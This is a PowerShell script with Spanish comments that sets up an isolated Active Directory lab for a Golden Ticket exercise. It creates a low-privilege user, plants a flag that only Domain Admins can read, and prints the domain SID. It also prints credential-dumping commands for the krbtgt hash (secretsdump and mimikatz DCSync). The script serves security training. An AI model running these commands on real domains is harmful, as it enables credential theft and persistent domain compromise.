#requires -RunAsAdministrator
# === EJECUTAR EN: DC01 (como Domain Admin) ===
# Golden Ticket NO es una "mala config": presupone que YA controlas el dominio (tienes el
# hash NT de la cuenta krbtgt, normalmente vía DCSync). Con ese hash puedes FORJAR un TGT
# para cualquier usuario/grupo (incl. Domain Admins) => persistencia total y offline del KDC.
# Este setup prepara el lab: crea un usuario sin privilegios y un "tesoro" SOLO accesible a
# Domain Admins (para demostrar luego el acceso con el ticket forjado) e imprime los datos
# que necesita el atacante (Domain SID + cómo obtener el hash de krbtgt).
# Dominio AD de laboratorio AISLADO. Solo educativo.
param(
    [string]$User = 'lowpriv',
    [string]$Pass = 'P@ssw0rd123!'
)
$ErrorActionPreference = 'Stop'
Import-Module ActiveDirectory

# 1. Usuario sin privilegios (foothold simulado)
if (-not (Get-ADUser -Filter "sAMAccountName -eq '$User'" -ErrorAction SilentlyContinue)) {
    New-ADUser -Name $User -SamAccountName $User -Enabled $true `
        -AccountPassword (ConvertTo-SecureString $Pass -AsPlainText -Force) -PasswordNeverExpires $true
    Write-Host "[+] Usuario $User / $Pass creado." -ForegroundColor Green
}

# 2. "Tesoro" accesible solo a Domain Admins (para verificar el golden ticket)
$flag = 'C:\DA-Only'
if (-not (Test-Path $flag)) { New-Item -ItemType Directory -Path $flag | Out-Null }
"FLAG{golden_ticket_ok}" | Out-File "$flag\secret.txt" -Encoding UTF8
icacls $flag /inheritance:r /grant:r "Domain Admins:(OI)(CI)F" "SYSTEM:(OI)(CI)F" /T | Out-Null

# 3. Datos que necesita el atacante
$sid = (Get-ADDomain).DomainSID.Value
Write-Host "`n[i] Domain SID : $sid" -ForegroundColor Yellow
Write-Host "[i] Dominio    : $((Get-ADDomain).DNSRoot)" -ForegroundColor Yellow
Write-Host "[i] Obtener el hash NT de krbtgt (necesario para forjar):" -ForegroundColor Yellow
Write-Host "      secretsdump.py <dom>/<DA>@<DC> -just-dc-user krbtgt" -ForegroundColor Gray
Write-Host "      (o mimikatz)  lsadump::dcsync /user:krbtgt" -ForegroundColor Gray
Write-Host "[i] Luego ejecuta exploit.sh en Kali con SID + hash de krbtgt." -ForegroundColor Yellow
